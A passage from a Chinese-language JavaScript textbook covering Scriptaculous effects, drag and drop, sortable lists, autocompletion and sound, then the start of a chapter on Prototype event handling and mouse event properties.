视觉效果有几个可用选项，有些是特定于效果本身的。下表 10.14 列出了几个更常用的选项及其描述。

| 选项名称 | 类型 | 描述 |
| :--- | :--- | :--- |
| duration | Number | 效果的持续时间，以秒为单位 |
| from | Number | 设置效果开始时图像的透明度，范围从 0.0 到 1.0 |
| to | Number | 设置效果结束时图像的透明度，范围从 0.0 到 1.0 |
| delay | Number | 效果开始前等待的秒数 |

Table 10.14 常见效果选项

除了选项之外，你还可以设置各种事件方法或“回调”，在效果动画的某些点触发。可能的回调列在表 10.15 中。这些方法中的每一个都将触发事件的 Effect 对象的引用作为参数。Effect 对象有几个有用的属性和方法，其中一些列在表 10.16 中。

在尝试使用 Scriptaculous 的效果事件之前，你可能需要先阅读事件章节。理解标准 DOM 事件将让你更好地了解 Scriptaculous 效果中事件的工作原理。

| 方法名称 | 描述 |
| :--- | :--- |
| beforeStart | 在效果开始前调用 |
| beforeUpdate | 在效果动画的每次迭代中调用，在绘制一帧之前 |
| afterUpdate | 在效果动画的每次迭代中调用，在绘制一帧之后 |
| afterFinish | 在效果结束后调用 |

Table 10.15 效果事件

| 属性名称 | 描述 |
| :--- | :--- |
| element | 应用效果的元素。 |
| options | 传递给效果的选项。 |
| startOn, finishOn | 开始和结束时间 |

| 方法名称 | 描述 |
| :--- | :--- |
| cancel() | 停止效果 |

Table 10.16 效果事件的属性和方法

作为示例，让我们重新审视本章开头涉及面团男孩的练习。我们将对示例进行一些简单的修改：摇晃的持续时间应加快到 0.3 秒（默认值为 0.5 秒），并且在效果结束后，h1 标题应读作 "Hoo-hoo!"。示例 10.24 显示了一种天真的代码方法。

```html
<h1 id="title">Tickle the Doughboy!</h1>
<div id="doughboy">
    <img src="doughboy.jpg" alt="dough boy" />
</div>

window.onload = function() {
    $("doughboy").onclick = tickle;
};

function tickle() {
    $("doughboy").shake({
        duration: 0.3
    });
    $("title").innerHTML = "Hoo-hoo!";
}
```

![](img/b9238616310716971170a44e5b96fc70_415_0.png)

## 示例 10.24 在效果后显示文本的错误尝试

如果你运行这段代码，应该会发现这并不完全奏效：文本内容在效果开始后立即更改，而不是在效果停止后更改。Scriptaculous 视觉效果是异步运行的，因此控制流在动画开始后立即返回给调用者。这允许你在动画运行时继续执行代码。如果我们想在动画停止时运行一些特殊代码，必须将该代码放在 afterFinish 的回调方法中。示例 10.25 显示了修正后的过程。

```
window.onload = function() {
    $("doughboy").onclick = tickle;
};

function tickle() {
    $("doughboy").shake({
        duration: 0.3,
        afterFinish: cheer
    })
}

function cheer(effect) {
    $("title").innerHTML = "Hoo-hoo";
}
```

## 示例 10.25 在效果后显示文本

## 切换效果

你也可以通过构建 Effect.toggle 对象来切换元素的可见性。构造函数的第一个参数是其唯一必需参数，即元素的引用或 id。可选的第二个参数指示切换时使用的动画类型（Appear/Fade、Slide、Blind），可选的第三个参数是匿名选项对象。

```
new Effect.toggle(element or id, ['appear' | 'slide' | 'blind'], [options]);
```

## 示例 10.26 切换效果的语法模板

## 10.2.2 拖放

除了动画之外，Scriptaculous 还提供了实现拖放行为的简单方法。该库的拖放功能封装在两个类中，即 Draggable 和其对应类 Droppable。Sortable 是另一个有用的 Scriptaculous 类，它建立在这两个类之上，涉及可重新排列的列表。

## 可拖动元素

如果你可以通过单击元素、按住并将其拖动到新位置来移动它，Scriptaculous 就会将其视为“可拖动”。你可以使用现在熟悉的 Scriptaculous 惯用法使元素可拖动：使用元素的 id 或引用作为参数构建一个 Draggable 对象。

```
new Draggable(element or id, [options]);
```

## 示例 10.27 构建 Draggable 元素的语法模板

与视觉效果类似，Draggable 构造函数可以通过带有选项/值对的匿名对象接受各种选项和回调方法。这些选项的一部分列在表 10.17 中。请注意，revert 和 snap 可以分配为文字值或回调方法，具体行为取决于传递的值类型而略有不同。





| 选项名称 | 类型 | 描述 |
| :--- | :--- | :--- |
| handle | 元素或字符串 | 用于“拖动”Draggable 对象的元素引用或 id；默认为 Draggable 元素本身。 |
| revert | 布尔值、字符串或函数 | 如果设置为 true，拖动结束时元素将返回其原始位置；如果为 false，元素始终保持在拖动到的位置。如果设置为 "failure"，仅当元素被移入可放置区域时才保持在拖动到的位置；否则返回其原始位置。可放置区域必须定义 onDrop。也可以是回调函数。 |
| snap | 布尔值、整数或函数 | 如果设置为 false，则不发生吸附。如果设置为整数，则使用该整数作为水平和垂直吸附的最小增量值。如果设置为函数，则使用其返回值进行吸附。 |
| zindex | 整数 | 可拖动项的 z-index；默认为 1000。 |
| constraint | 字符串 | 如果设置为 "horizontal" 或 "vertical"，拖动将仅限于水平或垂直方向进行。 |
| ghosting | 布尔值 | 如果为 true，则克隆元素并拖动克隆体，直到克隆体被放置前原始元素保持原位。默认为 false。 |
| starteffect, endeffect | 效果 | 元素开始或停止拖动时使用的视觉效果。默认为 Effect.Opacity。 |
| scroll | 元素 | 指定在到达边界时要滚动的元素；默认关闭。例如，如果希望在拖动到窗口边缘时浏览器滚动，则设置为 window。 |

## 可放置目标元素

Scriptaculous 中“可放置”的含义与其语言内涵并不完全一致：可放置元素并不是“可被放置的东西”，而是对被放置在其上的可拖动对象做出反应的区域。你可以将可放置元素视为可拖动项的放置区域或着陆垫。当可拖动元素被拖动到可放置区域时，该区域要么“接受”该对象，要么忽略它；可拖动元素和可放置元素的各种设置定义了对象在被接受或失败时会发生什么。

可放置元素的语法与我们过去看到的也略有不同。要声明一个区域为可放置，请将元素添加到全局 Droppables 对象中。

```
Droppables.add(element or id, [options]);
```

## 示例 10.28 创建可放置元素的语法模板

这也可以将标准匿名选项对象作为参数，可用的选项和回调列表如表 10.18 所示。

| 选项名称 | 类型 | 描述 |
| :--- | :--- | :--- |
| accept | 字符串或数组 | 可放置元素仅接受具有一个或多个这些类的可拖动元素。 |
| hoverclass | 字符串 | 当被接受的可拖动元素悬停在其上时，可放置元素将具有这个额外的 CSS 类。注意：你 _必须_ 将 CSS 规则定义为 #id.classname 才能使其工作。仅写 .classname 可能无效。 |
| greedy | 布尔值 | 如果为 true，则不查找可拖动元素下方的其他可放置元素 |

| 回调名称 | 描述 |
| :--- | :--- |
| onHover | 当可拖动元素移动到可放置元素上方且该可放置元素会接受它时调用。接受可拖动元素和可放置元素作为参数。 |
| onDrop | 当可拖动元素在可放置元素上方释放且该可放置元素接受它时调用。将可拖动元素和可放置元素作为参数。如果可放置元素要接受 revert 为 "failure" 的可拖动对象，则需要定义 onDrop。 |

表 10.18 可放置选项和回调

可拖动元素和可放置元素应始终定义高度和宽度。因此，大多数可拖动元素是块级元素，但 img 元素具有隐式定义的高度和宽度，也可以使用。

## 示例程序：纸娃娃

拖放的一个有趣应用是纸娃娃页面。纸娃娃的衣服和配饰是可拖动元素（带透明背景的图片），而娃娃本身（另一张图片）是可放置区域。我们希望的页面外观如图 10.2 所示。

![](img/b9238616310716971170a44e5b96fc70_418_0.png)

图 10.2 纸娃娃预期外观

首先编写 HTML 代码。页面分为两个部分：娃娃图片和衣服图片。我们为每个部分创建 div，用 id 标记它们，并用相应的图片填充这些 div。为了使页面更有条理，我们添加 CSS 样式将娃娃浮动到左侧，并允许衣服围绕它环绕。我们为娃娃添加灰色边框和背景，以及 20px 的外边距以美观。（我们本来需要担心衣服和配饰的 z-index，但我们特意选择了不重叠的配饰以避免此问题。）

```html
<div id="dollbody">
 <img src="body.png" alt="doll body"/>
 </div>
 <div id="dollcloset">
 <img src="blackhair.png" alt="black hair" />
 <img src="blondehair.png" alt="blonde hair" /> <br />
 <img src="bluedress.png" alt="blue dress" />
 <img src="reddress.png" alt="red dress" />
 <img src="casual.png" alt="casual" /> <br />
 <img src="shoes.png" alt="shoes" />
 </div>
```

```css
#dollbody {
 background-color: #FCFCFC;
 border: solid 2px gray;
 float: left;
 height: 616px; /* dimensions of image */
 margin: 20px;
 width: 388px;
}
```

## 示例 10.29 纸娃娃 HTML/CSS 代码

现在编写并附加 JavaScript 代码。首先使衣服可拖动。为此，使用 $$ 函数获取 dollcloset 区域中的所有 img 元素，然后为每个 img 元素构造一个新的 Draggable 对象。

```javascript
window.onload = function() {
 var clothes = $$("#dollcloset img");
 for (var i = 0; i < clothes.length; i++) {
 new Draggable(clothes[i]);
 }
};
```

## 示例 10.30 使衣服可拖动

仅需这几行代码，我们程序的大部分功能就已完成：你可以将衣服拖放到娃娃上。太棒了！

但在庆祝之前，让我们对程序做一些改进。如果娃娃买了太多衣物，我们刚写的代码中一个微妙的错误就会显现出来，假设娃娃的衣柜里有 50 件不同的连衣裙。如果我们想让娃娃试穿第 50 件连衣裙，就必须滚动到页面底部，导致娃娃位于屏幕顶部之外。但当我们尝试将第 50 件连衣裙拖回娃娃处时，就会卡住：到达边界时窗口不会滚动。要修复此问题，必须将 scroll 选项设置为 window。（注意我们指的是 window DOM 对象，而不是字符串设置。）

```javascript
window.onload = function() {
 var clothes = $$("#dollcloset img");
 for (var i = 0; i < clothes.length; i++) {
 new Draggable(clothes[i], {
 scroll: window
 });
 }
};
```

## 示例 10.31 修订后的可拖动代码

我们还想做的另一项改进是改善衣物的组织方式。目前，我们可以随意移动衣物，很快就会使屏幕杂乱，导致衣物选择难以查看。我们可以通过限制可拖动对象的移动来改进这一点：如果可拖动元素被移动到可放置区域（即娃娃身体），则该元素应可自由移动；否则，它应返回原来的位置。

可以通过在可拖动元素上设置 revert 选项来实现这种移动行为。当 revert 设置为 true 时，拖动后元素将返回其原始位置。不过，我们不希望元素始终还原——相反，我们将 revert 设置为 "failure"，这是一个特殊字符串，告诉 Scriptaculous 仅当元素被拖放到并被可放置区域接受时才让其保持在拖放位置。

因此，我们还必须将 dollbody 元素注册为可放置区域。我们通过调用 Droppables 对象的 add 方法并将 dollbody id 传递给该方法来实现这一点。

最后，我们还必须为可放置元素定义 onDrop 回调方法。这是 Scriptaculous 的一个愚蠢特性：除非定义了可放置元素的 onDrop 回调方法，否则它不会接受任何可拖动对象。这似乎是一个 bug，希望在未来的 Scriptaculous 版本中得到修复。目前，我们只需将 onDrop 设置为一个空的匿名函数。

```javascript
window.onload = function() {
 var clothes = $$("#dollcloset img");
 for (var i = 0; i < clothes.length; i++) {
 new Draggable(clothes[i], {
 scroll: window,
 revert: "failure"
 });
 }
};

Droppables.add("dollbody", {
 onDrop: function() {} // hack so that Droppables accept Draggables
 });
};
```

## 示例 10.32 最终纸娃娃代码

## 可排序列表

Scriptaculous 库还提供了通过拖放列表项将列表设为“可排序”的手段。该行为在 Sortable 类中实现，你可以通过调用 Sortable 的 create 方法为列表赋予此行为。该方法将可排序项的父元素作为参数，例如列表的 ul 或 ol 的引用。（从技术上讲，Sortable 可用于使任何容器的子元素通过拖放变为可排序，但在这本书中我们将



仅讨论列表。有关其他类型可排序容器的更多信息，请参阅参考文献中的Scriptaculous文档。)

```
Sortable.create(element or id, [options]);
```

### 示例 10.33 创建可排序列表的语法模板

Sortable.create 还可以接受一个匿名选项对象，下表 10.19 中列出了其中一些选项。在内部，Scriptaculous 使用 Draggable 和 Droppables 对象来实现 Sortable 行为，因此某些选项与我们在前面那些部分中看到的选项非常相似。

| 选项名称 | 类型 | 说明 |
|---|---|---|
| only | string or array | 列表将仅对带有至少一个这些类的项目进行排序。（类似于 Droppables 的 accept 选项） |
| constraint | string | 将列表项的移动限制为 "horizontal" 或 "vertical"。与 Draggable 的选项相同。 |
| containment | boolean | 为 true 时，启用不同 Sortable 列表之间的拖放。 |
| ghosting | boolean | 如果设置为 true，Sortable 的拖动元素将被克隆并显示为 "ghost"，即其原始元素的表示，而不是直接拖动原始元素。有关更多详细信息，请参见下文。默认为 false。 |
| dropOnEmpty | boolean | 如果设置为 true，当容器内不再有元素时，Sortable 容器将变成一个 Droppable，可以接收一个 Draggable（根据 containment 规则）作为子元素。默认为 false。 |
| scroll | Element | 指定到达边界时要滚动的元素；默认关闭。与 Draggable 的选项相同。 |
| 回调名称 | 说明 | |
| onChange | 拖动过程中排序发生变化时调用。当从一个 Sortable 拖动到另一个 Sortable 时，每个 Sortable 上的回调都会调用一次。将受影响的元素作为其参数。 | |
| onUpdate | 拖动结束且 Sortable 的顺序以任何方式更改时调用。当从一个 Sortable 拖动到另一个 Sortable 时，每个 Sortable 上的回调都会调用一次。将容器作为其参数。请注意，Sortable 中包含的元素的 id 属性必须按本章所述命名。 | |

### 表 10.19 Sortable 选项和回调

可排序列表适用于各种应用，尤其是表单和用户生成的内容。例如，以下代码允许用户对赛季结束时足球队排名的预测进行排序。我们在要排序的列表上设置一个 id，然后在该列表上调用 Sortable.create。

```
<h1>NFC North Division Standings: Make your prediction</h1>
<ol id="teams">
<li>Green Bay Packers</li>
<li>Chicago Bears</li>
<li>Minnesota Vikings</li>
<li>Detroit Lions</li>
</ol>
```

```
window.onload = function() {
    Sortable.create("teams");
};
```

### 示例 10.34 创建可排序列表

但是，如果重新访问页面，可排序列表不会自动“记住”列表的重新排序顺序。在示例中，页面刷新时足球队会恢复到原始顺序。保存重新排序后的列表必须通过 Ajax 发布到服务器或表单提交自行实现。

此任务中可能有用的两个回调方法是 Sortable 的 onChange 和 onUpdate，如表 10.19 所述。例如，要在用户每次重新排序时将列表顺序保存到服务器，可以在列表的 onUpdate 处理程序中发出 Ajax POST 请求，将修订后的列表顺序发布到服务器。然后，当页面刷新时，可以通过 Ajax GET 请求检索保存的值，并通过 DOM 填充列表。示例 10.35 中展示了此功能的一些入门代码，但代码细节留给读者作为练习。

```
var WEB_SERVICE = 'http://www.example.com/service.php';
window.onload = function() {
    // ajax request to get saved order of list
    new Ajax.Request(WEB_SERVICE, {
        method: "get",
        onSuccess: loadlist
    });
};
```

```
function loadlist(ajax) {
    // process ajax.responseText, order elements in list ...
    Sortable.create("teams", {
        onUpdate: savelist
    });
}
```

```
function savelist() {
    // make an Ajax request to save the list ...
}
```

### 示例 10.35 可排序列表 Ajax 代码

使用 onUpdate 时有一件非常重要的事情需要知道：除非每个 li 都有一个形式为 listID_index 的 id，例如 "teams_0"，否则 onUpdate 事件将不起作用。更新后的 HTML 代码如示例 10.36 所示。

```
<h1>NFC North Division Standings: Make your prediction</h1>
<ol id="teams">
<li id="teams_0">Green Bay Packers</li>
<li id="teams_1">Chicago Bears</li>
<li id="teams_2">Minnesota Vikings</li>
<li id="teams_3">Detroit Lions</li>
</ol>
```

### 示例 10.36 可排序列表更新后的 HTML 代码

通常你可能希望创建可通过 DOM 操作添加和删除 li 元素而动态增长和缩小的可排序列表。如果尝试使用迄今所学的知识来实现这一点，可能会遇到一些奇怪的错误：某些列表项可能不再可拖动，或者某些项不允许你拖动周围的其他项。这是 Scriptaculous 的又一个怪癖：每次在 DOM 中修改可排序列表或其元素时，都必须在列表上再次调用 Sortable.create 以保持正确的排序行为。

偶尔你可能希望完全禁用列表上的排序。可以通过在列表上调用 Sortable.destroy 来实现。

```
Sortable.destroy(element or id);
```

### 示例 10.37 禁用排序的语法模板

## 10.2.3 控件和声音

控件是我们将要考察的 Scriptaculous 库的最后一个组件。Scriptaculous 为输入控件提供了一些时髦的 UI 增强功能。然而，Scriptaculous 并非主要是一个小部件库，如果您需要为网站添加更多有趣的控件，我们建议您研究 Dijit 之类的库。

### 自动完成功能

自动完成功能是文本输入框的一个功能，它会为正在框中输入的值建议可能的“补全”。输入框会猜测用户可能想要输入的单词，并提供一个动态变化的建议下拉菜单，用户可以使用这些建议来完成字段。自动完成功能是增强 UI 的好方法：它有助于减少输入错误，并帮助用户高效地填写表单或搜索框。

Scriptaculous 提供了一种基于前缀字符串实现自动完成功能的文本框的方法。获取自动完成选项有两种方式：通过本地数组或通过向数据库发送 Ajax 请求，但本文仅介绍本地数组。要为文本框启用自动完成功能，请使用示例 10.38 中所示的格式创建 Autocompleter.Local 对象。

```
new Autocompleter.Local(
 element or id of text box,
 element or id of div,
 array of choices,
 {
 options
 });
```

### 示例 10.38 自动完成功能文本框的语法模板

必须创建一个空 div 来存储自动完成匹配项。Scriptaculous 会将可能匹配项的 ul 插入到此 div 中。要控制其格式，必须使用 CSS 为列表设置样式，使其看起来更美观。用户可以通过按上下箭头选择项目，每个选中的项目都会被赋予“selected”类，你可以在 CSS 中为其设置样式以实现高亮显示效果。示例 10.39 展示了 70 年代乐队列表的自动完成功能。

```
<input id="bands70s" size="40" type="text" />
<div id="bandlistarea"></div>
```

```
window.onload = function() {
new Autocompleter.Local(
"bands70s",
"bandlistarea",
["ABBA", "AC/DC", "Aerosmith", "America", "Bay City Rollers", ...],
{}
});
};
```

### 示例 10.39 自动完成功能文本框

### 就地编辑器

Scriptaculous 提供了文本项目就地编辑的功能；例如，当用户单击 div 中的文本时，它会变成一个文本输入框以更改该文本。要使元素可就地编辑，请使用示例 10.40 中所示的语法创建一个新的 Ajax.InPlaceEditor 对象。

```
new Ajax.InPlaceEditor(
element,
url,
{
options
}
);
```

### 示例 10.40 可就地编辑元素的语法模板

当用户编辑项目时，Scriptaculous 会将更改后的内容以名为 value 的参数 POST 到列出的 URL。Scriptaculous 文档中描述了几个选项。

### 声音

播放声音可能很麻烦，因为这需要你理解多媒体的 HTML 标签，并且涉及用于播放媒体类型的浏览器插件。Scriptaculous 有一个有用的 Sound 对象来简化此过程。它可以播放 WAV、MP3、MIDI 和许多其他格式，仅受用户浏览器及其支持的类型限制。你必须将多媒体文件上传到网络；它无法播放本地硬盘上的文件。表 10.20 列出了这些方法。

| 方法名称 | 说明 |
| :--- | :--- |
| Sound.play("url"); | 播放声音或音乐文件 |
| Sound.disable(); | 停止未来声音的播放（不停止当前正在播放的声音） |
| Sound.enable(); | 重新启用声音播放（在调用 Sound.disable() 之后） |

### 表 10.20 声音播放方法





## 自检

- 6. Scriptaculous 中哪条语句会使 id 为 header 的元素淡出？
- 7. 如果你希望最初隐藏的元素稍后出现，在 HTML 代码中必须做什么？
- 8. 创建效果的两种语法是什么？分别展示一个示例。
- 9. 选项如何传递给 Scriptaculous 效果？你如何使 id 为 header 的元素在 5 秒内淡出？
- 10. 展示 HTML/JavaScript 代码，以创建一个可排序的项目符号列表，列出你最喜欢的电视节目。

## 章节摘要

- Prototype 库为 JavaScript 添加了许多有用功能，例如对 DOM 的扩展、事件驱动编程的改进以及跨浏览器兼容性修复。
- Prototype 为标准 JavaScript 类型（如数组、数字、字符串和其他对象）添加了许多方法。
- Prototype 允许你通过其 $ 函数按 id 访问元素。
- Prototype 可以通过其 getStyle 方法访问元素的样式。
- Prototype 提供了更简单的方式来遍历 DOM 树，尤其是其 $$ 函数，它接受一个 CSS 选择器字符串参数，并返回与选择器匹配的所有 DOM 元素。
- Scriptaculous 是构建在 Prototype 之上的 JavaScript 库，允许你为页面添加动画、拖放和其他有用效果。
- Scriptaculous 中的视觉效果被添加为每个 DOM 元素对象的方法，例如 shake 和 fade 方法。在元素上调用这些方法会产生效果。每个效果方法都可以接受一组作为参数的选项，表示为匿名对象。
- Scriptaculous 通过名为 Draggable 的类型实现其拖放功能，用于可拖动的对象，以及 Droppable 用于可放置对象的目标。
- Scriptaculous 允许你通过将列表转换为 Sortable 对象来重新排列列表内容。重新排列后的顺序也可以使用 Ajax 备份到服务器。
- Scriptaculous 允许你创建一个自动完成列表，它检查用户输入的文本并建议以该文本开头的更长字符串。自动完成功能可以从服务器使用 Ajax 获取候选字符串列表。

## 参考文献

- Prototype 主页：http://www.prototypejs.org/
- 如何扩展 Prototype 的 DOM：http://www.prototypejs.org/learn/extensions
- Prototype 参考图表：
  - http://www.developer.com/img/2007/01/prototype1280.png
- Scriptaculous 主页：http://script.aculo.us/
- Scriptaculous 维基 (API)：http://wiki.github.com/madrobby/scriptaculous
- Scriptaculous 教程：http://www.tutorialspoint.com/script.aculo.us/

# 第 11 章 事件

![](img/b9238616310716971170a44e5b96fc70_426_0.png)

## 简介

在本章中，我们将探讨 JavaScript 程序中出现的更多类型的事件以及处理这些事件的有趣方式。这些事件的示例包括鼠标手势、按键、一般页面事件（如加载和卸载）、表单提交事件以及使用定时器的动画。

- 本章大纲
  - 11.1 事件处理
  - 11.1.1 事件对象
  - 11.1.2 鼠标事件
  - 11.1.3 键盘和文本事件
  - 11.1.4 表单事件
  - 11.1.5 页面事件
  - 11.1.6 定时器事件
  - 11.2 案例研究：乘法测验
  - 11.2.1 初始 HTML/CSS 内容
  - 11.2.2 问题和猜测
  - 11.2.3 时间限制
  - 11.2.4 最终文件内容

本章中展示的代码假设读者已经了解 Prototype JavaScript 库。Prototype 包含许多对 JavaScript 和 DOM 的有用添加和修复，使在 JavaScript 程序中处理事件变得更加容易和愉快。

## 11.1 事件处理

在过去几章中，我们已经看到如何使用 click 事件处理基本鼠标单击（通过向元素附加 onclick 处理程序），但这只是 JavaScript 中可以处理的众多事件之一。在本节中，我们将探讨其他类型的事件并编写处理它们的程序。回顾向元素附加事件处理程序的方式，如示例 11.1 所示。

```
element.onevent = function;
```

### 示例 11.1 附加事件处理程序的语法模板

例如，在本章后面，我们将了解当用户将鼠标移动到给定元素上时发生的 mousemove 事件。要为 id 为 target 的元素附加名为 myHandler 的事件处理程序到此事件，我们将编写：

```
$("#target").onmousemove = myHandler;
```

事件的名称与 DOM 元素的该事件属性相似但不完全相同。例如，click 事件对应于 DOM 中的 onclick 事件属性。当你在本章的表格中看到事件名称（如 load 或 mouseup）时，相应的事件属性是 onload 或 onmouseup。

不幸的是，目前关于事件应如何工作要么缺乏标准，要么标准不完整。因此，每个构建浏览器的组织基本上都发明了自己的事件系统。这些系统在很大程度上相似，但如果你做任何复杂的事情，你会很快遇到令人沮丧的不兼容性和错误。

Prototype 在修复和标准化 JavaScript 中的事件方面做得非常出色。但是，为了充分利用其功能，我们必须以 Prototype 的方式附加事件处理程序。如果我们使用 Prototype 的语法附加事件处理程序，Prototype 会在幕后做一些额外工作，以确保发生的任何事件都会被修改为在任何浏览器上以相同的方式工作。

Prototype 通过在元素上调用 observe 方法并传递两个参数来附加事件处理程序：事件名作为字符串，不带 "on" 前缀，以及要用作事件处理程序的函数。语法如示例 11.2 所示。

```
element.observe("eventName", function);
```

### 示例 11.2 附加事件处理程序的语法模板 (Prototype)

例如，上面的 mousemove 事件处理程序将以 Prototype 的方式附加如下：

```
$("target").observe("mousemove", myHandler);
```

以 Prototype 的方式附加事件处理程序的另一个好处是，如果需要，你可以为同一事件附加多个处理程序。

为了保持理智，我们选择在本节的所有示例中都使用 Prototype 来帮助我们处理事件。使用传统 JavaScript 逐一了解各种不兼容性以及如何解决它们既令人困惑又浪费页面空间，尤其是 Prototype 已经为我们修复了大部分问题。如果你不想使用 Prototype，并想学习如何自己摸索，请参阅本章参考文献部分中的 Quirksmode 页面以获取更多信息。

### 11.1.1 事件对象

每当调用任何事件处理程序时，都会传递一个表示发生的事件的参数。我们迄今编写的事件处理函数没有声明任何这样的参数，因为我们不需要与它交互。但是，如果你愿意，可以在处理程序中声明此参数并检查其状态，以了解更多关于发生的事件的信息。声明此类处理程序的语法模板如示例 11.3 所示。

```
function name(event) {
 statements;
}
```

### 示例 11.3 带事件参数的事件处理程序语法模板

仅通过声明事件参数就能获取有关事件的信息，这可能看起来很奇怪。你甚至不需要更改附加事件处理程序的代码。但 JavaScript 就是这样工作的；参数是可选的，如果你声明它，你就会收到它并可以检查它。事件对象有几个属性，具体取决于发生的事件类型。每个事件都有一个 type 属性，如表 11.1 所示。我们不经常使用该属性，因为通常我们只需通过调用的函数就知道发生了什么类型的事件。

| 属性名 | 类型 | 描述 |
|---|---|---|
| type | string | 事件类型，例如 "click" 或 "mousedown" |

### 表 11.1 所有事件对象共有的属性

（FYI，如果我们不使用 Prototype，Internet Explorer 将无法使用此声明事件参数的模型。我们将不得不改为访问名为 window.event 的另一个事件对象。多亏了 Prototype，我们不需要为这些事情烦恼！）

Prototype 还为每个事件对象添加了几个方法来增强其功能。这些方法列于表 11.2 中。特别有用的是 stop 方法，它中止事件的正常行为。例如，当按下鼠标按钮或输入按键时，如果我们处理该事件并在其上调用 stop()，则正常的单击/按键行为将消失。因此，可以制作不可单击的按钮或仅接受某些字符（例如仅字母或数字）作为用户输入的文本框。我们将在本章的后面部分探讨这一点。





| 方法名 | 描述 |
|---|---|
| element() | 事件发生所在的元素（替代 which、srcElement） |
| stop() | 取消事件的默认行为 |
| stopObserving() | 移除事件处理程序 |

### 表 11.2 Prototype 的事件方法

## 11.1.2 鼠标事件

JavaScript 包含与鼠标操作相关的事件，例如移动、按下和释放按钮、进入和离开元素以及双击。这些事件在表 11.3 中列出。有些与按钮按下相关，例如 mousedown、mouseup 和 click。其他与光标移动相关，例如 mousemove、mouseover 和 mouseout。

当用户单击鼠标按钮时，会发生一系列事件。首先，当用户按下鼠标按钮时，会发生 mousedown 事件。然后，当用户释放按钮时，首先会发生 mouseup 事件，接着会发生 click 事件。你可能会问为什么既有 mouseup 事件又有 click 事件。有可能在不构成单击的情况下按下并释放鼠标。如果在按钮按下和释放之间鼠标光标移动了几个像素以上，浏览器会认为用户是在拖动而不是单击，因此不会发生 click 事件。不过，mousedown 和 mouseup 事件仍然会发生（中间夹杂着多个 mousemove 事件）。

| 事件名 | 发生时机 |
|---|---|
| click | 单击对象（鼠标按下后释放） |
| dblclick | 双击对象（连续两次快速单击） |
| mousedown | 按下鼠标按钮 |
| mousemove | 鼠标光标在该元素内移动 |
| mouseout | 鼠标光标离开该元素 |
| mouseover | 鼠标光标进入该元素 |
| mouseup | 释放鼠标按钮 |

### 表 11.3 鼠标事件

当鼠标光标分别进入或退出给定元素所占据的屏幕部分时，会发生 mouseover 和 mouseout 事件。这可用于产生悬停效果，例如当鼠标光标位于元素上方时启用/禁用或高亮显示元素。示例 11.4 展示了一个带有段落的页面，当鼠标进入该段落时，会递减剩余啤酒瓶数的计数。

```
<p id="beercounter">99 bottles of beer</p>

var beerCount = 99;

window.onload = function() {
    $("beercounter").observe("mouseover", countBeers);
};

function countBeers() {
    $("beercounter").innerHTML = (--beerCount) + " bottles of beer";
}
```

![](img/b9238616310716971170a44e5b96fc70_430_0.png)

### 示例 11.4 mouseover 事件

## 鼠标事件属性

鼠标事件尤其具有许多与事件发生位置的 x/y 坐标以及按下的按钮（如果有）相关的其他属性。但是，各种浏览器在提供哪些属性方面存在许多不兼容性。表 11.4 列出了一些常见属性，但我们实际上不建议使用其中任何属性，因为您的代码不太可能在多个浏览器中工作。

通常我们想知道鼠标事件发生时的 x/y 坐标。您可以询问鼠标事件其相对于以下四个位置左上角的 x/y 位置：

- 用户的计算机屏幕（screenX 和 screenY）
- 整个网页（pageX 和 pageY）
- 屏幕上页面的可见部分（clientX 和 clientY）
- 事件发生所在的元素（offsetX 和 offsetY）（Firefox 中缺失）

图 11.1 说明了这些属性之间的几个差异。当您滚动浏览器窗口时，clientX 和 clientY 会发生变化，但 pageX 和 pageY 不会。

尽管近期有所改善，但鼠标位置在历史上一直是浏览器不兼容性严重的领域。例如，即使在现在，Firefox 也不支持其他浏览器支持的 offsetX 和 offsetY 属性。此外，旧版浏览器为 clientX 和 clientY 提供错误的值，还存在其他不兼容性。

| 属性名 | 描述 |
| :--- | :--- |
| clientX, clientY | 相对于浏览器窗口/选项卡左上角的坐标 |
| screenX, screenY | 相对于整个屏幕左上角的坐标 |
| offsetX, offsetY | 相对于事件发生元素左上角的坐标（在 Firefox 中无效） |
| pageX, pageY | 相对于整个文档左上角的坐标 |

### 表 11.4 鼠标事件坐标属性

![](img/b9238616310716971170a44e5b96fc70_431_0.png)

### 图 11.1 鼠标事件的相对 x/y 坐标

示例 11.5 设置了一个单一事件处理程序来监听三种不同的鼠标事件。当事件发生时，页面上会显示文本，显示事件的类型（例如 mousedown 或 mouseover），以及事件发生位置相对于页面左上角的 x/y 坐标。

在短时间内可能会发生许多 mousemove 事件。当鼠标在元素上移动时，每次位置变化（每秒可能发生多次）都会发生另一个 mouseover 事件。除非用户移动鼠标非常快，否则每次事件之间的 x/y 位置变化通常只有几个像素。

```
<div id="status">Move the mouse on me!</div>
```

```
window.onload = function() {
$("#status").observe("mousedown", showCoordinates);
$("#status").observe("mouseover", showCoordinates);
$("#status").observe("mouseup", showCoordinates);
};

// Called when any of several mouse events occurs on the status area.
function showCoordinates(event) {
$("status").innerHTML = "A " + event.type + " event occurred at (" +
event.pageX + ", " + event.pageY + ")";
}
```

![](img/b9238616310716971170a44e5b96fc70_431_1.png)

### 示例 11.5 使用鼠标事件对象

您可以询问鼠标事件对象一些其他内容，但方式不太标准。例如，事件存储了对其发生所在元素的引用，但这在各浏览器之间不标准。Firefox 将其称为 target，而其他浏览器将其称为 srcElement。您还可以询问鼠标事件按下了哪个按钮，如果是与按钮相关的事件（例如 click 或 mousedown）。要检查的属性称为 button，但其值在各浏览器之间不标准。Firefox 将左键值设为 0；IE 将其设为 1。表 11.5 列出了这些标准化程度较差的鼠标事件属性。我们建议您不要使用它们（Prototype 提供了获取此信息的更好方法，稍后我们将看到）。

像这样的浏览器不兼容性令人沮丧。取决于您想要做什么，如果不在 JS 代码中通过检查 navigator.appName 来测试用户使用的浏览器，要使事情在所有浏览器中工作可能非常困难。但如果可能，我们希望避免这样做，因为这会创建脆弱的脚本，可能无法在未来或我们未检查的浏览器中工作。

| 属性名 | 描述 |
|---|---|
| button | 如果有，按下/释放了哪个鼠标按钮；IE 对左/右/中按钮返回 1/2/4（非标准）；Firefox/其他对左/右/中按钮返回 0/1/2 |
| layerX, layerY | 等同于 pageX/Y；非标准，请勿使用 |
| srcElement | 触发事件的元素；在 Firefox 中无效 |
| target | 触发事件的元素；仅限 Firefox |

### 表 11.5 JavaScript 鼠标事件属性（非标准且不推荐）

Prototype 尝试通过向所有事件对象添加一组新方法来帮助我们，如表 11.6 所示。我们建议使用这些方法，因为这有助于您避免表 11.5 中的非标准属性。isLeftClick 方法可帮助您确定性地测试是按下了左键还是右键。element 方法可确定性地返回事件发生所在的元素（尽管我们不经常使用该方法，因为通常这存储相同的信息）。

| 方法名 | 描述 |
